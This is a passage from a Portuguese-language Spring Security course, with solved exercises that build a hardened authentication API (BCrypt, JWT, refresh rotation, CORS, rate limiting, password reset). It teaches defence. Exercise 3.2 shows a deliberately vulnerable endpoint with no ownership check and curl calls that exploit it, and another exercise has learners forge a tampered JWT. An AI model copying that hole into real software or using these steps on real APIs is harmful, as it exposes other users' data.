> Validar só o texto da URL não impede um host que resolve para `169.254.169.254`.

P: Por que validar o tipo real do arquivo enviado, e não a extensão?
+ Porque a extensão é parte do nome e pode ser trocada à vontade pelo cliente
- Porque extensões não existem em `multipart`
- Porque o Spring remove a extensão
- Porque o navegador não envia o nome
> O mesmo vale para o `Content-Type` declarado: ele vem do cliente.

P: Qual é o propósito do STRIDE?
+ Transformar "será que é seguro?" em seis perguntas concretas sobre um fluxo
- Classificar vulnerabilidades por gravidade
- Substituir testes de segurança
- Medir a cobertura de testes
> É uma técnica de modelagem de ameaças, aplicada sobre o desenho antes de o código existir.
```

---

## Prática guiada: da senha protegida à API endurecida

Doze exercícios **resolvidos**, construindo uma API de autenticação peça por peça. Cada nível assume o anterior, e ao fim do nível 4 você tem o projeto integrador quase inteiro.

| Nível | O que você pratica | Exercícios | Tempo |
| --- | --- | --- | --- |
| 1 — Primeiros passos | Ligar o Security, hash de senha, papéis | 1.1 a 1.3 | ~2 h |
| 2 — Fundamentos aplicados | Usuários no banco, JWT, rotas por papel | 2.1 a 2.3 | ~5 h |
| 3 — Intermediário | Refresh com rotação, posse do dado, CORS | 3.1 a 3.3 | ~5 h |
| 4 — Avançado | Rate limit, recuperação de senha | 4.1 a 4.2 | ~4 h |
| 5 — Desafio | Endurecimento e testes, sem solução pronta | 5.1 | ~4 h |

> Tudo aqui roda **na sua máquina**. Nunca aponte estes exercícios para sistemas de terceiros.

---

### Nível 1 — Primeiros passos

#### 1.1 O que muda ao adicionar o starter

**Objetivo:** ver o padrão seguro do Boot antes de configurar qualquer coisa.
**Usa:** aula 1.

```xml
<dependency>
    <groupId>org.springframework.boot</groupId>
    <artifactId>spring-boot-starter-security</artifactId>
</dependency>
```

```java
@RestController
class RotasController {
    @GetMapping("/api/publico/ping")   String publico()  { return "pong"; }
    @GetMapping("/api/privado/dados")  String privado()  { return "segredo"; }
}
```

Suba sem configurar nada e leia o log:

```text
Using generated security password: 8f3a2c10-5b7e-4a9d-bc21-7e0f4d6a1b33
This generated password is for development use only.
```

```bash
curl -i localhost:8080/api/publico/ping            # 401
curl -s -u user:8f3a2c10-... localhost:8080/api/publico/ping   # pong
```

Agora assuma o controle:

```java
@Configuration
@EnableWebSecurity
class SecurityConfig {

    @Bean
    SecurityFilterChain api(HttpSecurity http) throws Exception {
        return http
            .csrf(AbstractHttpConfigurer::disable)                 // API Bearer; veja o 3.3
            .sessionManagement(s -> s.sessionCreationPolicy(SessionCreationPolicy.STATELESS))
            .authorizeHttpRequests(a -> a
                .requestMatchers("/api/publico/**").permitAll()
                .anyRequest().authenticated())                     // negar por padrão
            .httpBasic(Customizer.withDefaults())
            .build();
    }
}
```

**Verifique:**

```bash
curl -i localhost:8080/api/publico/ping     # 200, sem credencial
curl -i localhost:8080/api/privado/dados    # 401
```

```yaml
logging.level.org.springframework.security: DEBUG
```

Liste, a partir do log, os filtros que a sua requisição atravessou e em que ordem. Esse é o exercício.

---

#### 1.2 Senhas: o certo e o errado, lado a lado

**Objetivo:** sentir na prática por que hash rápido não serve.
**Usa:** aula 4.

```java
package br.com.loja.pratica.seguranca;

import java.security.MessageDigest;
import java.util.HexFormat;
import org.springframework.boot.CommandLineRunner;
import org.springframework.security.crypto.bcrypt.BCryptPasswordEncoder;
import org.springframework.stereotype.Component;

@Component
class ComparacaoDeHash implements CommandLineRunner {

    @Override public void run(String... args) throws Exception {
        String senha = "MinhaSenhaForte#2026";

        var sha = MessageDigest.getInstance("SHA-256");
        System.out.println("sha256 #1 = " + HexFormat.of().formatHex(sha.digest(senha.getBytes())));
        System.out.println("sha256 #2 = " + HexFormat.of().formatHex(sha.digest(senha.getBytes())));

        var bcrypt = new BCryptPasswordEncoder(12);
        String h1 = bcrypt.encode(senha), h2 = bcrypt.encode(senha);
        System.out.println("bcrypt #1 = " + h1);
        System.out.println("bcrypt #2 = " + h2);
        System.out.println("h1 == h2 ? " + h1.equals(h2));                 // false
        System.out.println("matches h1? " + bcrypt.matches(senha, h1));    // true
        System.out.println("matches h2? " + bcrypt.matches(senha, h2));    // true

        for (int custo = 8; custo <= 14; custo += 2) {
            long t0 = System.nanoTime();
            new BCryptPasswordEncoder(custo).encode(senha);
            System.out.printf("custo %2d -> %4d ms%n", custo, (System.nanoTime() - t0) / 1_000_000);
        }
    }
}
```

**Verifique:** os dois SHA-256 são idênticos (daí as *rainbow tables*); os dois BCrypt são diferentes e ambos passam em `matches`. Anote os tempos e **escolha o seu custo**: o maior que fique entre 100 e 500 ms na sua máquina.

**Vá além:** tente `bcrypt.encode()` com uma senha de 100 caracteres e descubra o limite de 72 bytes.

---

#### 1.3 Papéis e os códigos 401 e 403

**Objetivo:** distinguir "não sei quem é você" de "sei, mas você não pode".
**Usa:** aulas 2 e 11.

```java
@Bean
PasswordEncoder passwordEncoder() { return new BCryptPasswordEncoder(12); }

@Bean
UserDetailsService usuariosDeTeste(PasswordEncoder encoder) {
    return new InMemoryUserDetailsManager(
        User.withUsername("ana").password(encoder.encode("senha-de-teste-1")).roles("USER").build(),
        User.withUsername("root").password(encoder.encode("senha-de-teste-2")).roles("ADMIN", "USER").build());
}
```

```java
http.authorizeHttpRequests(a -> a
    .requestMatchers("/api/publico/**").permitAll()
    .requestMatchers("/api/admin/**").hasRole("ADMIN")
    .requestMatchers("/api/**").hasAnyRole("USER", "ADMIN")
    .anyRequest().denyAll());
```

```java
@RestController
class AdminController {
    @GetMapping("/api/admin/usuarios") List<String> listar() { return List.of("ana", "root"); }
}
```

**Verifique os três casos:**

```bash
curl -i localhost:8080/api/admin/usuarios                          # 401 (sem credencial)
curl -i -u ana:senha-de-teste-1 localhost:8080/api/admin/usuarios  # 403 (autenticada, sem papel)
curl -i -u root:senha-de-teste-2 localhost:8080/api/admin/usuarios # 200
```

**Pegadinha proposital:** troque `hasRole("ADMIN")` por `hasRole("ROLE_ADMIN")` e veja o 403 aparecer até para o root. O Spring já acrescenta o prefixo.

---

### Nível 2 — Fundamentos aplicados

#### 2.1 Usuários de verdade, no banco

**Objetivo:** substituir os usuários em memória pelo banco da Fase 5.
**Usa:** aulas 3 e 4.

```sql
-- V10__usuarios.sql
create table usuario (
  id            bigint generated always as identity primary key,
  email         varchar(180) not null,
  senha_hash    varchar(100) not null,
  nome          varchar(120) not null,
  ativo         boolean      not null default true,
  token_version integer      not null default 0,
  falhas_login  integer      not null default 0,
  bloqueado_ate timestamptz,
  criado_em     timestamptz  not null default now(),
  constraint uk_usuario_email unique (email)
);

create table papel (
  id bigint generated always as identity primary key,
  nome varchar(40) not null unique
);
insert into papel (nome) values ('ADMIN'), ('USER');

create table usuario_papel (
  usuario_id bigint not null references usuario(id) on delete cascade,
  papel_id   bigint not null references papel(id),
  primary key (usuario_id, papel_id)
);
```

```java
@Service
class UsuarioDetailsService implements UserDetailsService {

    private final UsuarioRepository repo;
    UsuarioDetailsService(UsuarioRepository repo) { this.repo = repo; }

    @Override
    @Transactional(readOnly = true)
    public UserDetails loadUserByUsername(String email) {
        Usuario u = repo.buscarComPapeis(email)
            .orElseThrow(() -> new UsernameNotFoundException("Credenciais inválidas"));
        return new UsuarioAutenticado(u, u.getPapeis().stream()
            .map(p -> new SimpleGrantedAuthority("ROLE_" + p.getNome()))
            .collect(Collectors.toList()));
    }
}
```

```java
@Query("select distinct u from Usuario u left join fetch u.papeis where lower(u.email) = lower(:email)")
Optional<Usuario> buscarComPapeis(@Param("email") String email);
```

```java
@Service
class CadastroService {

    @Transactional
    public void cadastrar(CadastroRequest req) {
        Papel user = papeis.findByNome("USER").orElseThrow();
        try {
            repo.saveAndFlush(new Usuario(req.email().toLowerCase().trim(),
                encoder.encode(req.senha()), req.nome(), Set.of(user)));   // papel vem do SERVIDOR
        } catch (DataIntegrityViolationException e) {
            log.info("e-mail já cadastrado");       // resposta igual nos dois casos
        }
    }
}
```

**Verifique:**

```bash
curl -i -X POST localhost:8080/api/auth/cadastro -H 'Content-Type: application/json' \
  -d '{"email":"ana@x.com","senha":"senha-de-teste-123","nome":"Ana"}'          # 202

# repita o MESMO cadastro: a resposta deve ser idêntica (202), sem dizer que já existe
curl -i -X POST localhost:8080/api/auth/cadastro -H 'Content-Type: application/json' \
  -d '{"email":"ana@x.com","senha":"outra-senha-456","nome":"Ana"}'              # 202 também

curl -s -u ana@x.com:senha-de-teste-123 localhost:8080/api/privado/dados
```

```sql
select email, left(senha_hash, 7) as prefixo, length(senha_hash) from usuario;
-- $2a$12$ | 60   ← nunca a senha em claro
```

---

#### 2.2 Emitindo e validando JWT

**Objetivo:** login que devolve token, e API que o valida sem sessão.
**Usa:** aulas 5 e 6.

```xml
<dependency>
    <groupId>org.springframework.boot</groupId>
    <artifactId>spring-boot-starter-oauth2-resource-server</artifactId>
</dependency>
```

```yaml
app:
  jwt:
    secret: ${JWT_SECRET:troque-isto-por-um-segredo-de-pelo-menos-32-bytes}
    issuer: http://localhost:8080
    audience: app-web
    access-ttl: PT15M
```

```java
@Configuration
class JwtConfig {

    @Bean SecretKey chave(@Value("${app.jwt.secret}") String segredo) {
        return new SecretKeySpec(segredo.getBytes(StandardCharsets.UTF_8), "HmacSHA256");
    }

    @Bean JwtEncoder jwtEncoder(SecretKey chave) {
        return new NimbusJwtEncoder(new ImmutableSecret<>(chave));
    }

    @Bean JwtDecoder jwtDecoder(SecretKey chave, @Value("${app.jwt.issuer}") String emissor) {
        NimbusJwtDecoder decoder = NimbusJwtDecoder.withSecretKey(chave)
            .macAlgorithm(MacAlgorithm.HS256).build();
        decoder.setJwtValidator(JwtValidators.createDefaultWithIssuer(emissor));
        return decoder;
    }

    @Bean AuthenticationManager authenticationManager(AuthenticationConfiguration cfg) throws Exception {
        return cfg.getAuthenticationManager();
    }
}
```

```java
@Service
class TokenService {

    private final JwtEncoder encoder;
    private final String emissor, audiencia;
    private final Duration ttl;

    String emitir(UsuarioAutenticado u) {
        Instant agora = Instant.now();
        JwtClaimsSet claims = JwtClaimsSet.builder()
            .issuer(emissor).audience(List.of(audiencia))
            .subject(u.getId().toString())
            .issuedAt(agora).expiresAt(agora.plus(ttl))
            .id(UUID.randomUUID().toString())
            .claim("email", u.getUsername())
            .claim("roles", u.getAuthorities().stream().map(GrantedAuthority::getAuthority)
                .filter(a -> a.startsWith("ROLE_")).map(a -> a.substring(5)).toList())
            .build();
        return encoder.encode(JwtEncoderParameters.from(
            JwsHeader.with(MacAlgorithm.HS256).build(), claims)).getTokenValue();
    }
}
```

```java
@RestController
@RequestMapping("/api/auth")
class AuthController {

    private final AuthenticationManager authManager;
    private final TokenService tokens;

    @PostMapping("/login")
    TokenResposta login(@Valid @RequestBody LoginRequest req) {
        Authentication auth = authManager.authenticate(
            UsernamePasswordAuthenticationToken.unauthenticated(req.email(), req.senha()));
        return new TokenResposta(tokens.emitir((UsuarioAutenticado) auth.getPrincipal()), "Bearer", 900);
    }
}

record LoginRequest(@NotBlank @Email String email, @NotBlank String senha) {
    @Override public String toString() { return "LoginRequest[email=%s, senha=***]".formatted(email); }
}
record TokenResposta(String accessToken, String tokenType, long expiresIn) {}
```

```java
@Bean
JwtAuthenticationConverter conversor() {
    var authorities = new JwtGrantedAuthoritiesConverter();
    authorities.setAuthoritiesClaimName("roles");
    authorities.setAuthorityPrefix("ROLE_");
    var c = new JwtAuthenticationConverter();
    c.setJwtGrantedAuthoritiesConverter(authorities);
    return c;
}
```

```java
http.oauth2ResourceServer(o -> o.jwt(j -> j.jwtAuthenticationConverter(conversor())));
```

**Verifique:**

```bash
TOKEN=$(curl -s -X POST localhost:8080/api/auth/login -H 'Content-Type: application/json' \
  -d '{"email":"ana@x.com","senha":"senha-de-teste-123"}' | jq -r .accessToken)

echo $TOKEN | cut -d. -f2 | base64 -d 2>/dev/null; echo    # leia o payload: NÃO é criptografado
curl -s -H "Authorization: Bearer $TOKEN" localhost:8080/api/eu | jq
curl -i -H "Authorization: Bearer $TOKEN.adulterado" localhost:8080/api/eu   # 401
```

**Exercício central:** copie o payload, troque `"roles":["USER"]` por `["ADMIN"]`, recodifique em Base64 e monte um token novo com a assinatura antiga. Confirme que a API devolve **401**. É a assinatura fazendo o trabalho dela.

---

#### 2.3 Erros padronizados na cadeia de filtros

**Objetivo:** 401 e 403 saírem no mesmo formato dos erros do controller.
**Usa:** aulas 1 e 2.

```java
http.exceptionHandling(e -> e
    .authenticationEntryPoint((req, res, ex) -> problema(res, 401, "Não autenticado", req))
    .accessDeniedHandler((req, res, ex) -> problema(res, 403, "Acesso negado", req)));
```

```java
private static void problema(HttpServletResponse res, int status, String titulo, HttpServletRequest req)
        throws IOException {
    res.setStatus(status);
    res.setContentType(MediaType.APPLICATION_PROBLEM_JSON_VALUE);
    res.setCharacterEncoding("UTF-8");
    res.getWriter().write("""
        {"type":"about:blank","title":"%s","status":%d,"instance":"%s"}"""
        .formatted(titulo, status, req.getRequestURI()));
}
```

```java
@RestControllerAdvice
class SegurancaExceptionHandler {

    @ExceptionHandler(AuthenticationException.class)
    ProblemDetail naoAutenticado(AuthenticationException ex) {
        ProblemDetail pd = ProblemDetail.forStatusAndDetail(HttpStatus.UNAUTHORIZED, "Credenciais inválidas");
        pd.setTitle("Não autenticado");
        return pd;      // mesma mensagem para e-mail inexistente e senha errada
    }
}
```

**Verifique** que os três cenários devolvem JSON no mesmo formato:

```bash
curl -s localhost:8080/api/eu | jq                                          # 401 (filtro)
curl -s -H "Authorization: Bearer $TOKEN_USER" localhost:8080/api/admin/usuarios | jq   # 403 (filtro)
curl -s -X POST localhost:8080/api/auth/login -H 'Content-Type: application/json' \
  -d '{"email":"naoexiste@x.com","senha":"qualquer-coisa"}' | jq            # 401 (controller)
```

E compare: o login com e-mail inexistente e o login com senha errada devem produzir respostas **idênticas**, byte a byte.

---

### Nível 3 — Intermediário

#### 3.1 Refresh token com rotação

**Objetivo:** sessão longa sem token longo, e detecção de roubo.
**Usa:** aulas 5 e 6.

```sql
-- V11__refresh_token.sql
create table refresh_token (
  id         bigint generated always as identity primary key,
  usuario_id bigint      not null references usuario(id) on delete cascade,
  token_hash varchar(64) not null unique,          -- SHA-256, nunca o token puro
  familia    uuid        not null,
  expira_em  timestamptz not null,
  usado      boolean     not null default false,
  criado_em  timestamptz not null default now()
);
create index idx_refresh_familia on refresh_token (familia);
```

```java
@Service
class RefreshService {

    @Transactional
    public TokenResposta renovar(String refreshBruto) {
        String hash = sha256(refreshBruto);
        RefreshToken token = repo.findByTokenHash(hash)
            .orElseThrow(() -> new BadCredentialsException("Refresh token inválido"));

        if (token.isUsado()) {                              // reuso = provável roubo
            repo.revogarFamilia(token.getFamilia());
            log.warn("reuso detectado usuario={} familia={}", token.getUsuarioId(), token.getFamilia());
            throw new BadCredentialsException("Sessão encerrada por segurança");
        }
        if (token.getExpiraEm().isBefore(Instant.now())) {
            throw new BadCredentialsException("Refresh token expirado");
        }

        token.marcarUsado();                                // rotação
        return emitirPar(carregar(token.getUsuarioId()), token.getFamilia());
    }

    static String sha256(String v) {
        try {
            return HexFormat.of().formatHex(MessageDigest.getInstance("SHA-256")
                .digest(v.getBytes(StandardCharsets.UTF_8)));
        } catch (NoSuchAlgorithmException e) { throw new IllegalStateException(e); }
    }
}
```

```java
static String gerarOpaco() {
    byte[] b = new byte[32];
    new SecureRandom().nextBytes(b);                        // SecureRandom, nunca Random
    return Base64.getUrlEncoder().withoutPadding().encodeToString(b);
}
```

**Verifique o ciclo inteiro:**

```bash
R1=$(curl -s -X POST localhost:8080/api/auth/login -H 'Content-Type: application/json' \
     -d '{"email":"ana@x.com","senha":"senha-de-teste-123"}' | jq -r .refreshToken)

R2=$(curl -s -X POST localhost:8080/api/auth/refresh -H 'Content-Type: application/json' \
     -d "{\"refreshToken\":\"$R1\"}" | jq -r .refreshToken)     # ok, token novo

curl -i -X POST localhost:8080/api/auth/refresh -H 'Content-Type: application/json' \
     -d "{\"refreshToken\":\"$R1\"}"                            # 401: reuso detectado

curl -i -X POST localhost:8080/api/auth/refresh -H 'Content-Type: application/json' \
     -d "{\"refreshToken\":\"$R2\"}"                            # 401 TAMBÉM: a família caiu
```

```sql
select left(token_hash, 10) as hash, usado, familia from refresh_token order by criado_em;
-- nenhuma linha guarda o token em claro
```

---

#### 3.2 BOLA: o ataque de trocar o número

**Objetivo:** reproduzir a falha nº 1 em APIs e corrigi-la de duas formas.
**Usa:** aula 12.

```java
// VULNERÁVEL: autentica, mas não confere o dono
@GetMapping("/api/pedidos/{id}")
PedidoDto buscar(@PathVariable Long id) { return PedidoDto.de(repo.findById(id).orElseThrow()); }
```

```bash
# crie dois usuários e um pedido para cada um, depois:
curl -s -H "Authorization: Bearer $TOKEN_ANA" localhost:8080/api/pedidos/1 | jq   # dela:  200
curl -s -H "Authorization: Bearer $TOKEN_ANA" localhost:8080/api/pedidos/2 | jq   # do Bruno: 200 ← FALHA
```

```java
// CORREÇÃO 1 — o dono entra na consulta (preferida: o dado nem é carregado)
@GetMapping("/api/pedidos/{id}")
PedidoDto buscar(@PathVariable Long id, @AuthenticationPrincipal UsuarioAutenticado u) {
    return repo.findByIdAndClienteId(id, u.getId())
        .map(PedidoDto::de)
        .orElseThrow(() -> new RecursoNaoEncontrado("pedido", id));   // 404, não 403
}
```

```java
// CORREÇÃO 2 — bean de autorização, reutilizável em vários métodos
@Component("pedidoAuth")
class PedidoAuthorization {
    private final PedidoRepository repo;
    public boolean ehDono(Long pedidoId, Authentication auth) {
        return auth.getPrincipal() instanceof UsuarioAutenticado u
            && repo.existsByIdAndClienteId(pedidoId, u.getId());
    }
}

@PreAuthorize("hasRole('ADMIN') or @pedidoAuth.ehDono(#id, authentication)")
public PedidoDto detalhar(Long id) { /* … */ }
```

```java
@Configuration @EnableMethodSecurity
class MethodSecurityConfig {}          // sem isto, @PreAuthorize é DECORAÇÃO: não dá erro, só não funciona
```

**Verifique:**

```bash
curl -i -H "Authorization: Bearer $TOKEN_ANA" localhost:8080/api/pedidos/2    # 404 agora
curl -i -H "Authorization: Bearer $TOKEN_ADMIN" localhost:8080/api/pedidos/2  # 200
curl -i -H "Authorization: Bearer $TOKEN_ANA" localhost:8080/api/pedidos/1    # 200 (o dela)
```

**Por que 404 e não 403:** responder 403 confirma que o pedido 2 existe. Em uma API pública, isso é vazamento de informação.

**Vá além:** repita o teste no `DELETE` e na listagem. É comum alguém proteger o `GET` e esquecer os outros.

---

#### 3.3 CORS para o front local, sem abrir tudo

**Objetivo:** fazer um front em outra porta funcionar, entendendo o preflight.
**Usa:** aula 13.

```bash
mkdir -p /tmp/front && cat > /tmp/front/index.html <<'HTML'
<!doctype html><meta charset="utf-8"><title>teste CORS</title>
<button onclick="chamar()">Chamar a API</button><pre id="saida"></pre>
<script>
async function chamar() {
  try {
    const r = await fetch('http://localhost:8080/api/publico/ping', {
      headers: { 'X-Correlation-Id': 'front-teste' }     // cabeçalho custom força o preflight
    });
    document.getElementById('saida').textContent = await r.text();
  } catch (e) { document.getElementById('saida').textContent = 'ERRO: ' + e; }
}
</script>
HTML
cd /tmp/front && python3 -m http.server 3000
```

Abra `http://localhost:3000` e clique. O console mostra o erro de CORS. Agora configure:

```java
@Bean
CorsConfigurationSource corsConfigurationSource(
        @Value("${app.cors.origens}") List<String> origens) {
    var cfg = new CorsConfiguration();
    cfg.setAllowedOrigins(origens);                       // lista EXATA, nunca "*"
    cfg.setAllowedMethods(List.of("GET","POST","PUT","PATCH","DELETE","OPTIONS"));
    cfg.setAllowedHeaders(List.of("Authorization","Content-Type","X-Correlation-Id"));
    cfg.setExposedHeaders(List.of("Location"));
    cfg.setAllowCredentials(false);
    cfg.setMaxAge(Duration.ofHours(1));

    var source = new UrlBasedCorsConfigurationSource();
    source.registerCorsConfiguration("/api/**", cfg);
    return source;
}
```

```yaml
app.cors.origens: [ "http://localhost:3000" ]
```

```java
http.cors(Customizer.withDefaults());      // precisa estar NA cadeia
```

**Verifique o preflight na mão:**

```bash
curl -i -X OPTIONS localhost:8080/api/publico/ping \
  -H "Origin: http://localhost:3000" \
  -H "Access-Control-Request-Method: GET" \
  -H "Access-Control-Request-Headers: x-correlation-id"
# 200 + Access-Control-Allow-Origin: http://localhost:3000

curl -i -X OPTIONS localhost:8080/api/publico/ping -H "Origin: http://malicioso.com" \
  -H "Access-Control-Request-Method: GET"
# 403 Invalid CORS request

curl -s localhost:8080/api/publico/ping    # funciona: curl ignora CORS — ele NÃO protege a API
```

A última linha é a lição do exercício.

---

### Nível 4 — Avançado

#### 4.1 Rate limit no login

**Objetivo:** tornar força bruta inviável sem trancar o usuário legítimo.
**Usa:** aula 15.

```java
@Component
class RateLimitFilter extends OncePerRequestFilter {

    private static final int LIMITE = 5;
    private static final Duration JANELA = Duration.ofMinutes(1);
    private final StringRedisTemplate redis;

    RateLimitFilter(StringRedisTemplate redis) { this.redis = redis; }

    @Override
    protected boolean shouldNotFilter(HttpServletRequest req) {
        return !(req.getRequestURI().startsWith("/api/auth/") && "POST".equals(req.getMethod()));
    }

    @Override
    protected void doFilterInternal(HttpServletRequest req, HttpServletResponse res, FilterChain chain)
            throws ServletException, IOException {

        long bucket = Instant.now().getEpochSecond() / JANELA.toSeconds();
        String chave = "rl:%s:%s:%d".formatted(req.getRequestURI(), req.getRemoteAddr(), bucket);

        Long atual = redis.opsForValue().increment(chave);
        if (atual != null && atual == 1L) redis.expire(chave, JANELA);

        if (atual != null && atual > LIMITE) {
            res.setStatus(429);
            res.setHeader("Retry-After", String.valueOf(JANELA.toSeconds()));
            res.setHeader("X-RateLimit-Limit", String.valueOf(LIMITE));
            res.setHeader("X-RateLimit-Remaining", "0");
            res.setContentType(MediaType.APPLICATION_PROBLEM_JSON_VALUE);
            res.getWriter().write("""
                {"title":"Muitas tentativas","status":429,"detail":"Aguarde um minuto"}""");
            return;
        }
        res.setHeader("X-RateLimit-Remaining", String.valueOf(Math.max(0, LIMITE - (atual == null ? 0 : atual))));
        chain.doFilter(req, res);
    }
}
```

```java
// e o contador por CONTA, com atraso progressivo em vez de bloqueio permanente
@Component
class TentativasDeLogin {

    @EventListener @Transactional
    public void falhou(AuthenticationFailureBadCredentialsException e) {
        repo.findByEmailIgnoreCase(String.valueOf(e.getAuthentication().getName()))
            .ifPresent(u -> { u.registrarFalha(); if (u.getFalhasLogin() >= 10) u.bloquearPor(Duration.ofMinutes(15)); });
    }

    @EventListener @Transactional
    public void sucesso(AuthenticationSuccessEvent e) {
        repo.findByEmailIgnoreCase(e.getAuthentication().getName()).ifPresent(Usuario::zerarFalhas);
    }
}
```

**Verifique:**

```bash
for i in $(seq 1 7); do
  printf "tentativa %s -> " $i
  curl -s -o /dev/null -w "%{http_code}\n" -X POST localhost:8080/api/auth/login \
    -H 'Content-Type: application/json' -d '{"email":"ana@x.com","senha":"errada"}'
done
```

```text
tentativa 1 -> 401
...
tentativa 5 -> 401
tentativa 6 -> 429
tentativa 7 -> 429
```

```bash
redis-cli KEYS 'rl:*'      # veja a chave e o TTL
```

**Pergunta do exercício:** por que bloquear a **conta** para sempre após N falhas é uma má ideia? (O atacante erra de propósito e tranca a vítima para fora: a defesa vira o ataque.)

---

#### 4.2 Recuperação de senha que não vaza nada

**Objetivo:** o fluxo mais delicado da autenticação, feito direito.
**Usa:** aulas 4, 7 e 15.

```sql
-- V12__reset_senha.sql
create table reset_senha (
  id         bigint generated always as identity primary key,
  usuario_id bigint      not null references usuario(id) on delete cascade,
  token_hash varchar(64) not null unique,
  expira_em  timestamptz not null,
  usado      boolean     not null default false,
  criado_em  timestamptz not null default now()
);
```

```java
@Service
class ResetSenhaService {

    @Transactional
    public void solicitar(String email) {
        repo.findByEmailIgnoreCase(email).ifPresent(u -> {
            String token = gerarOpaco();                            // 32 bytes de SecureRandom
            resets.save(new ResetSenha(u.getId(), sha256(token),    // guarda só o HASH
                Instant.now().plus(Duration.ofMinutes(30))));
            eventos.publishEvent(new ResetSolicitado(u.getEmail(), token));   // envio assíncrono
        });
        // NADA fora do ifPresent: a resposta é 202 exista ou não o e-mail
    }

    @Transactional
    public void redefinir(String token, String novaSenha) {
        ResetSenha r = resets.findByTokenHash(sha256(token))
            .filter(x -> !x.isUsado())
            .filter(x -> x.getExpiraEm().isAfter(Instant.now()))
            .orElseThrow(() -> new TokenInvalido("Link inválido ou expirado"));

        Usuario u = usuarios.findById(r.getUsuarioId()).orElseThrow();
        if (encoder.matches(novaSenha, u.getSenhaHash()))
            throw new RegraDeNegocio("A nova senha deve ser diferente da atual");

        u.definirSenha(encoder.encode(novaSenha));
        u.incrementarTokenVersion();            // derruba os JWT antigos
        refreshTokens.revogarTodosDoUsuario(u.getId());
        r.marcarUsado();                        // uso ÚNICO
        eventos.publishEvent(new SenhaAlterada(u.getEmail()));     // avisa a vítima de um eventual roubo
    }
}
```

```java
@PostMapping("/esqueci-senha")
@ResponseStatus(HttpStatus.ACCEPTED)
void esqueci(@Valid @RequestBody EmailRequest req) { service.solicitar(req.email()); }
```

**Verifique os seis pontos:**

```bash
# 1) e-mail existente e 2) inexistente devem responder IGUAL
curl -i -X POST localhost:8080/api/auth/esqueci-senha -H 'Content-Type: application/json' \
  -d '{"email":"ana@x.com"}'          # 202
curl -i -X POST localhost:8080/api/auth/esqueci-senha -H 'Content-Type: application/json' \
  -d '{"email":"naoexiste@x.com"}'    # 202, mesmo corpo, tempo parecido
```

```sql
-- 3) o banco guarda só o hash
select left(token_hash, 12), expira_em, usado from reset_senha;
```

```bash
# 4) redefinir funciona uma vez
curl -i -X POST localhost:8080/api/auth/redefinir-senha -H 'Content-Type: application/json' \
  -d "{\"token\":\"$TOKEN_DO_LOG\",\"novaSenha\":\"nova-senha-de-teste-9\"}"    # 204

# 5) o MESMO token de novo
curl -i -X POST localhost:8080/api/auth/redefinir-senha -H 'Content-Type: application/json' \
  -d "{\"token\":\"$TOKEN_DO_LOG\",\"novaSenha\":\"outra-senha-ainda\"}"        # 400

# 6) o access token antigo parou de valer
curl -i -H "Authorization: Bearer $TOKEN_ANTIGO" localhost:8080/api/eu          # 401
```

---

### Nível 5 — Desafio

#### 5.1 Endureça a API e prove com testes

**Objetivo:** fechar a fase. Sem solução: só critérios e pontos de partida.
**Usa:** aulas 11 a 16.

**O que construir sobre o que você já tem:**

1. Papéis e permissões no banco (`papel_permissao`), com `/api/admin/**` só para `ADMIN` e uma hierarquia `ADMIN > GERENTE > USER`.
2. Cabeçalhos de segurança: CSP restritiva, HSTS, `nosniff`, `frame-ancestors 'none'`, `Referrer-Policy`.
3. Auditoria das ações sensíveis (login, falha, troca de senha, mudança de papel) em tabela própria, sem dado sensível.
4. Suíte de testes de segurança que **prova as negativas**.
5. CI no GitHub Actions rodando os testes, `gitleaks` e o OWASP Dependency-Check.

**Critérios de aceite:**

```text
[ ] USER recebe 403 em /api/admin/**; sem token, 401
[ ] Usuário A recebe 404 ao pedir o recurso de B (em GET, PUT e DELETE)
[ ] curl -I mostra HSTS, CSP, nosniff, X-Frame-Options e Referrer-Policy
[ ] 6ª tentativa de login em 1 minuto devolve 429 com Retry-After
[ ] Nenhum erro devolve stack trace, SQL ou nome de classe
[ ] "papeis":["ADMIN"] no corpo do cadastro é recusado ou ignorado
[ ] Trocar a senha invalida todos os tokens anteriores
[ ] gitleaks não acha segredo nenhum no histórico
[ ] A suíte tem ao menos 10 testes NEGATIVOS e todos passam no CI
```

**Pontos de partida:**

```java
@Test void usuarioNaoAcessaRecursoDeOutro() throws Exception {
    mvc.perform(get("/api/pedidos/2").with(jwt().jwt(j -> j.subject("1"))))
       .andExpect(status().isNotFound());
}

@Test void cadastroIgnoraPapelEnviado() throws Exception { /* … */ }
@Test void tokenAdulteradoDa401() throws Exception { /* … */ }
@Test void sextaTentativaDa429() throws Exception { /* … */ }
```

```yaml
# .github/workflows/seguranca.yml
name: seguranca
on: [push, pull_request]
jobs:
  checagens:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@v4
        with: { fetch-depth: 0 }
      - uses: gitleaks/gitleaks-action@v2
      - uses: actions/setup-java@v4
        with: { distribution: temurin, java-version: '25' }
      - run: ./mvnw -B verify
      - run: ./mvnw -B org.owasp:dependency-check-maven:check
```

Quando os nove critérios passarem, você terá uma API de autenticação que resiste aos ataques mais comuns — e, mais importante, **testes que provam isso** a cada commit. A Fase 7 transforma essa suíte em algo completo.

---

## Projeto integrador: API de autenticação e perfis

**Objetivo:** construir uma API REST com **cadastro, login, recuperação de senha e perfis de acesso (administrador e usuário)**, aplicando os 11 tópicos. É a base de identidade que vai reaparecer nas Fases 7 (testes), 9 (mensageria) e 10 (gateway).

### Requisitos funcionais

| # | Requisito | Tópicos |
| --- | --- | --- |
| RF1 | **Cadastro** de usuário com e-mail e senha (perfil `USER` por padrão) | 2, 3, 8 |
| RF2 | **Login** que devolve *access token* (JWT, 15 min) e *refresh token* | 2, 4 |
| RF3 | **Renovação** do token com **rotação** do refresh token | 4 |
| RF4 | **Logout** (revoga o refresh token) | 4 |
| RF5 | **Recuperação de senha**: pedido por e-mail, link/token de uso único com expiração, redefinição | 3, 10 |
| RF6 | **Perfil do usuário**: `GET/PUT /api/eu` (só o próprio) | 8 |
| RF7 | **Área administrativa**: listar usuários, alterar perfil, desativar conta (só `ADMIN`) | 7 |
| RF8 | Troca de senha invalida tokens antigos (`tokenVersion`) | 4 |

### Requisitos de segurança

| # | Requisito | Tópicos |
| --- | --- | --- |
| RS1 | Senhas com **BCrypt** (custo medido) e tamanho mínimo/máximo validado | 3 |
| RS2 | **Mensagens uniformes** em login e recuperação (sem enumerar usuários) | 2, 10 |
| RS3 | **Rate limit** em login, cadastro e recuperação (429 + `Retry-After`) | 10 |
| RS4 | Bloqueio temporário/atraso progressivo após falhas consecutivas | 10 |
| RS5 | **CORS** com lista explícita de origens, por perfil de ambiente | 9 |
